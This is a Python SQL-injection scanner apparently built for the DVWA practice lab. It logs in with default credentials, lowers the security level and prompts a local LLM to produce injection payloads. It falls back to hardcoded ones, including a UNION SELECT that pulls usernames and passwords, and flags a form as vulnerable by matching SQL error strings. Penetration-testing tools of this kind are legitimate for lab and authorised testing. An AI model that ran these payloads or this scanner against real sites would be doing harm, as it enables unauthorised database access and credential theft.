import os
import sys
import json
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
from openai import OpenAI
import dotenv

dotenv.load_dotenv()

OLLAMA_BASE_URL = os.getenv("OLLAMA_BASE_URL", "http://localhost:11434/v1")
OLLAMA_MODEL = os.getenv("OLLAMA_MODEL", "qwen3:1.7b")

client = OpenAI(
    base_url=OLLAMA_BASE_URL,
    api_key="ollama"
)

print(f"[*] Using Ollama model: {OLLAMA_MODEL} at {OLLAMA_BASE_URL}")

# Generate payloads ONCE and reuse for all forms — avoids LLM timeout
_CACHED_PAYLOADS = None

def generate_llm_payloads(form_data):
    global _CACHED_PAYLOADS

    # Return cached payloads if already generated
    if _CACHED_PAYLOADS is not None:
        return _CACHED_PAYLOADS

    prompt = f"""
    You are an expert penetration tester. Generate 5 highly effective SQL injection payloads.
    Form details: {json.dumps(form_data)}
    
    Requirements:
    - Include error-based, union-based, and time-based payloads.
    - Respond ONLY with a valid JSON array of strings.
    - No markdown, no explanations, just the JSON array.
    
    Example: ["'", "' OR 1=1--", "' UNION SELECT null,database()--"]
    """
    try:
        response = client.chat.completions.create(
            model=OLLAMA_MODEL,
            messages=[{"role": "user", "content": prompt}]
        )
        text = response.choices[0].message.content.strip()

        if text.startswith("```json"):
            text = text[7:]
        if text.startswith("```"):
            text = text[3:]
        if text.endswith("```"):
            text = text[:-3]

        payloads = json.loads(text.strip())

        if isinstance(payloads, list) and len(payloads) > 0:
            _CACHED_PAYLOADS = payloads
            return payloads
        else:
            raise ValueError("LLM did not return a valid list.")

    except Exception as e:
        print(f"[-] LLM failed: {e}. Using default payloads.")
        _CACHED_PAYLOADS = [
            "'",
            "' OR 1=1--",
            "' OR '1'='1'--",
            "' UNION SELECT null,database()-- -",
            "' AND 1=0 UNION SELECT username,password FROM users-- -"
        ]
        return _CACHED_PAYLOADS


def login_dvwa(login_url, username="admin", password="password"):
    session = requests.Session()
    try:
        login_page = session.get(login_url)
        soup = BeautifulSoup(login_page.text, 'html.parser')
        user_token = soup.find('input', {'name': 'user_token'})
        user_token_value = user_token['value'] if user_token else None

        login_data = {
            'username': username,
            'password': password,
            'Login': 'Login'
        }
        if user_token_value:
            login_data['user_token'] = user_token_value

        response = session.post(login_url, data=login_data)

        if response.status_code == 200:
            print("[+] Login successful.")
            if not session.cookies.get('security'):
                session.cookies.set('security', 'low')
            print("[+] Security level forced to: low")
            return session
        else:
            print("[-] Login failed.")
            return None
    except Exception as e:
        print(f"[-] Login error: {e}")
        return None


def is_vulnerable(response_text, baseline_text=None):
    response_lower = response_text.lower()

    error_patterns = [
        "you have an error in your sql syntax",
        "warning: mysql",
        "unclosed quotation mark",
        "quoted string not properly terminated",
        "mysql_fetch",
        "mysql_num_rows",
        "supplied argument is not a valid mysql",
        "sql syntax",
        "mysql error",
        "database error",
    ]

    for pattern in error_patterns:
        if pattern in response_lower:
            print(f"    [!!] SQL error matched: '{pattern}'")
            return True

    # DVWA result markers — only flag if NOT in baseline
    dvwa_markers = ["first name:", "surname:", "user id exists"]
    for marker in dvwa_markers:
        if marker in response_lower:
            if baseline_text is None or marker not in baseline_text.lower():
                print(f"    [!!] Result marker appeared: '{marker}'")
                return True

    return False


def build_url(base_url, action):
    parsed = urlparse(action)
    if parsed.netloc:
        return base_url.rstrip('/') + '/' + parsed.path.lstrip('/')
    return urljoin(base_url.rstrip('/') + '/', action.lstrip('/'))


def get_baseline(url, method, form_inputs, session):
    try:
        safe_data = {}
        for inp in form_inputs:
            name = inp.get("name", "")
            inp_type = inp.get("type", "text")
            if inp_type == "submit":
                safe_data[name] = inp.get("value", "Submit") or "Submit"
            elif inp_type == "hidden":
                safe_data[name] = inp.get("value", "") or ""
            else:
                safe_data[name] = "1"

        if method == "post":
            r = session.post(url, data=safe_data, allow_redirects=True)
        else:
            r = session.get(url, params=safe_data, allow_redirects=True)

        if 'login.php' in r.url:
            return None
        return r.text
    except Exception:
        return None


def test_form(base_url, form, session, payloads):
    vulnerabilities = []

    action = form.get("action", "")
    if not action:
        return vulnerabilities

    url = build_url(base_url, action)
    method = form.get("method", "get").lower()
    all_inputs = form.get("inputs", [])

    print(f"    [*] Resolved URL: {url}")

    injectable_inputs = [
        inp for inp in all_inputs
        if inp.get("type") in ["text", "hidden", "password"] and inp.get("name")
    ]

    if not injectable_inputs:
        print("    [-] No injectable inputs found.")
        return vulnerabilities

    baseline_text = get_baseline(url, method, all_inputs, session)
    if baseline_text is None:
        print(f"    [-] Could not get baseline — skipping.")
        return vulnerabilities

    for input_field in injectable_inputs:
        name = input_field.get("name")
        print(f"\n    [~] Testing input: '{name}'")

        for payload in payloads:
            data = {}
            for inp in all_inputs:
                inp_name = inp.get("name", "")
                inp_type = inp.get("type", "text")
                if inp_name == name:
                    data[inp_name] = payload
                elif inp_type == "submit":
                    data[inp_name] = inp.get("value", "Submit") or "Submit"
                else:
                    data[inp_name] = inp.get("value", "") or ""

            try:
                if method == "post":
                    response = session.post(url, data=data, allow_redirects=True)
                    test_url = url
                else:
                    response = session.get(url, params=data, allow_redirects=True)
                    test_url = response.url

                if 'login.php' in response.url:
                    print(f"    [-] Session expired.")
                    return vulnerabilities

                print(f"    [->] {test_url}")
                print(f"    [->] Payload: {payload[:60]}...")

                if is_vulnerable(response.text, baseline_text):
                    print(f"    [!!] VULNERABLE! URL: {url} | Input: {name}")
                    vulnerabilities.append({
                        "url": url,
                        "method": method,
                        "input": name,
                        "payload": payload,
                        "type": "SQLi"
                    })

            except requests.RequestException as e:
                print(f"    [-] Request error: {e}")

    return vulnerabilities


def main():
    if len(sys.argv) < 3:
        print("Usage: python sqli_tester.py <base_url> <login_url> [crawler_output]")
        sys.exit(1)

    base_url = sys.argv[1]
    login_url = sys.argv[2]
    crawler_output = sys.argv[3] if len(sys.argv) > 3 else 'result.json'

    session = login_dvwa(login_url)
    if not session:
        sys.exit(1)

    try:
        with open(crawler_output, 'r') as f:
            crawler_data = json.load(f)
    except FileNotFoundError:
        print(f"[-] File '{crawler_output}' not found.")
        sys.exit(1)

    all_vulnerabilities = []
    forms = crawler_data.get('forms', [])

    if not forms:
        print("[-] No forms found.")
        sys.exit(1)

    print(f"[*] Found {len(forms)} forms to test")

    # Generate payloads ONCE before the loop
    print("[*] Generating LLM payloads (once for all forms)...")
    payloads = generate_llm_payloads(forms[0] if forms else {})
    print(f"[+] Using {len(payloads)} payloads for all forms.")

    for idx, form in enumerate(forms, 1):
        action = form.get('action', '')
        if not action or 'vulnerabilities' not in action:
            continue

        print(f"\n[*] Testing form {idx}: {action}")
        vulns = test_form(base_url, form, session, payloads)
        all_vulnerabilities.extend(vulns)

    os.makedirs('modules', exist_ok=True)
    with open('modules/sqli_vulnerabilities.json', 'w') as f:
        json.dump(all_vulnerabilities, f, indent=4)

    print(f"\n[+] Done. Found {len(all_vulnerabilities)} vulnerabilities.")
    print("[+] Saved to modules/sqli_vulnerabilities.json")


if __name__ == "__main__":
    main()